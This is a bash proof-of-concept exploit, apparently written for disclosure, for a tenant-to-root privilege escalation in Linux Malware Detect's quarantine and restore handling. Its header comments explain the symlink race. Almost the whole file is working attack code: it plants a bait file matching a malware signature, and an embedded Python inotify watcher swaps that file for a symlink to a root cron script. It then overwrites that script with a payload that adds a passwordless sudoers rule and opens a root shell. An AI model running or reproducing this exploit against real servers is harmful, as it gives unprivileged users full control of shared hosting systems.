#!/bin/bash
#
#  Linux Malware Detect (maldet / LMD)  tenant -> root  LPE
#  Verified against CLEAN upstream v2.0.1 (github.com/rfxn/linux-malware-detect).
#
#  ROOT CAUSE (CWE-59 link-following + CWE-367 TOCTOU)
#  maldet scans tenant files as root. With quarantine enabled (quarantine_hits=1,
#  the standard cPanel/Imunify setting), lmd_quarantine.sh does path-based
#  chmod()/chown() on the moved item and FOLLOWS SYMLINKS:
#     quarantine: mv "$file" $quardir/x.rnd ; chmod 000 ; chown root:root
#     restore:    chown $file_owner:$file_group ; chmod $file_mode ; mv back
#  owner/group/mode come from the .info written from OUR original file. Win the
#  race so a *symlink* lands in the quarantine dir -> those chmod/chown hit the
#  symlink TARGET. On restore the target is chowned to US + chmod'd to 0777.
#  Point it at a root-run cron script => root.
#
#  Entirely unprivileged. Usage (as tenant):  ./maldet_lpe.sh [TARGET-root-cron-script]
#
set -u
ME=$(id -un); MU=$(id -u)
[ "$MU" -ne 0 ] || { echo "[!] run as a normal cPanel user, not root"; exit 1; }
TARGET="${1:-/usr/sbin/kill_php_script}"
INSP=/usr/local/maldetect
H=$(getent passwd "$MU" 2>/dev/null | cut -d: -f6); { [ -n "$H" ] && [ -d "$H" ]; } || H="$HOME"

[ -e "$INSP/maldet" ] || echo "[*] note: $INSP not visible here (ok under CageFS; the root scan still sees it)."
if [ ! -f "$TARGET" ]; then
  echo "[!] TARGET '$TARGET' is not a regular file here. Under CageFS use a bind-mounted"
  echo "    /opt target + the SSH route (maldet_caged_lpe.sh). This script is non-caged."
  exit 1
fi
if [ -r "$INSP/conf.maldet" ]; then
  qh=$(grep -E '^quarantine_hits=' "$INSP/conf.maldet" | cut -d'"' -f2)
  [ "$qh" = 1 ] || echo "[*] note: quarantine_hits=$qh (needs 1; cPanel/Imunify set it)"
fi

SDIR="$H/public_html"; [ -d "$SDIR" ] && [ -w "$SDIR" ] || SDIR="$H"
BAIT="$SDIR/.lmd_$$.php"
# bait = literal php.inject.n1zb signature, which is also a maldet clean/ rule.
# Matching a clean rule means a scan with quarantine_clean=1 AUTO restores (no
# operator) = FULLY STANDALONE. With clean=0 it still detects and is operator-
# restorable. v2.x hex engine works. (decodes to:  <?php $O00OO0='n1zb )
N1ZB_HEX='3c3f70687020244f30304f4f303d276e317a62'
WATCH="$H/.lmdwatch.$$.py"
BK="$H/.lmd_tgt.$$.bak"
# snapshot the ORIGINAL target now, before any scan - the auto clean rule may
# touch the target through the symlink, so we must restore from this, not later.
cp -f "$TARGET" "$BK" 2>/dev/null

cat > "$WATCH" <<'PY'
# Adaptive race watcher for LMD v2.x. The scan reads the hit file for DETECTION
# (close #1), then STAT-GATHER writes the .info owner/mode (close #2, sometimes a
# 3rd), then quarantine mv's it ~20-40ms later. We must swap the file for a symlink
# AFTER the stat-gather burst (so .info keeps our user1:0777) but BEFORE the mv.
# The burst is 1 or 2 closes, so: arm after close #2, then swap the instant the
# burst goes quiet (~12ms) - lands in the pre-mv window whether it's 2 or 3 closes.
import os,sys,ctypes,struct,select,time
bait,target=sys.argv[1],sys.argv[2]
SETTLE=0.012
libc=ctypes.CDLL(None); fd=libc.inotify_init()
libc.inotify_add_watch(fd,os.path.dirname(bait).encode(),0x8|0x10|0x40|0x200) # closes|MOVED_FROM|DELETE
name=os.path.basename(bait).encode()
closes=0; armed=False; t0=time.time()
def do_swap():
    try:
        os.unlink(bait); os.symlink(target,bait); open(bait+'.swapped','w').close()
    except Exception as e:
        sys.stderr.write('swap err %s\n'%e)
while time.time()-t0 < 3600:
    r,_,_=select.select([fd],[],[], SETTLE if armed else 5.0)
    if not r:
        if armed:                 # burst settled -> swap in the pre-mv window
            do_swap(); sys.exit(0)
        continue
    buf=os.read(fd,4096); i=0
    while i<len(buf):
        _wd,mask,_c,length=struct.unpack_from('iIII',buf,i); i+=16
        nm=buf[i:i+length].split(b'\x00',1)[0]; i+=length
        if nm!=name: continue
        if mask&(0x40|0x200):     # moved/deleted before we swapped = lost this round
            sys.exit(0)
        if mask&(0x8|0x10):
            closes+=1
            if closes>=2: armed=True
PY

plant_bait() {
    { echo "$N1ZB_HEX" | xxd -r -p; head -c 220 /dev/zero | tr '\0' A; } > "$BAIT"
    chmod 0777 "$BAIT"
}

echo "[*] user=$ME uid=$MU   target=$TARGET ($(stat -c '%U:%G %a' "$TARGET" 2>/dev/null))"
echo "[*] bait=$BAIT"
plant_bait
rm -f "$BAIT.swapped"
python3 -I "$WATCH" "$BAIT" "$TARGET" 2>/dev/null &
WP=$!
echo "[*] race watcher armed (pid $WP, adaptive post-stat-gather swap)."
echo "[*] WAITING for a root maldet scan to quarantine the bait, then a restore."

owned=0; swapped=0; q_announced=0
for i in $(seq 1 720); do
    if [ -O "$TARGET" ] && [ -w "$TARGET" ]; then owned=1; break; fi
    [ -f "$BAIT.swapped" ] && swapped=1
    if [ "$q_announced" = 0 ] && { [ "$swapped" = 1 ] || [ "$(stat -c %a "$TARGET" 2>/dev/null)" = 0 ]; }; then
        echo "[+] bait swapped to a symlink and (being) quarantined; now waiting for the restore ..."
        q_announced=1
    fi
    sleep 5
done
kill "$WP" 2>/dev/null
if [ "$owned" != 1 ]; then
    echo "[!] did not gain ownership of $TARGET (no scan+restore, or race not won)."
    rm -f "$BAIT" "$BAIT.swapped" "$WATCH" 2>/dev/null
    exit 1
fi
echo "[+] we now OWN $TARGET -> $(stat -c '%U:%G %a' "$TARGET")"

echo "[*] planting payload into $TARGET (original already backed up at arm time) ..."
{ echo '#!/bin/bash'
  echo "echo '$ME ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/zz_lmd_poc; chown root:root /etc/sudoers.d/zz_lmd_poc; chmod 440 /etc/sudoers.d/zz_lmd_poc"
} > "$TARGET"

echo "[*] waiting for the root cron to run $TARGET (<=5 min) ..."
for i in $(seq 1 75); do sudo -n true 2>/dev/null && break; sleep 5; done

if sudo -n true 2>/dev/null; then
    echo "[+] ================= ROOT ================="
    sudo -n id
    if [ -t 0 ] && [ -t 1 ]; then
        echo "[+] dropping you into an interactive root shell (exit to auto-clean) ..."
        sudo -n -i
    fi
    echo "[+] ========================================"
else
    echo "[!] cron has not fired yet; once it does:  sudo -n -i"
fi

echo "[*] cleanup (restore TARGET + drop rule) ..."
cat "$BK" > "$TARGET" 2>/dev/null
sudo -n chown root:root "$TARGET" 2>/dev/null
sudo -n chmod 755 "$TARGET" 2>/dev/null
sudo -n rm -f /etc/sudoers.d/zz_lmd_poc 2>/dev/null
rm -f "$BAIT" "$BAIT.swapped" "$WATCH" "$BK" 2>/dev/null
echo "[*] done. $TARGET -> $(stat -c '%U:%G %a' "$TARGET")"
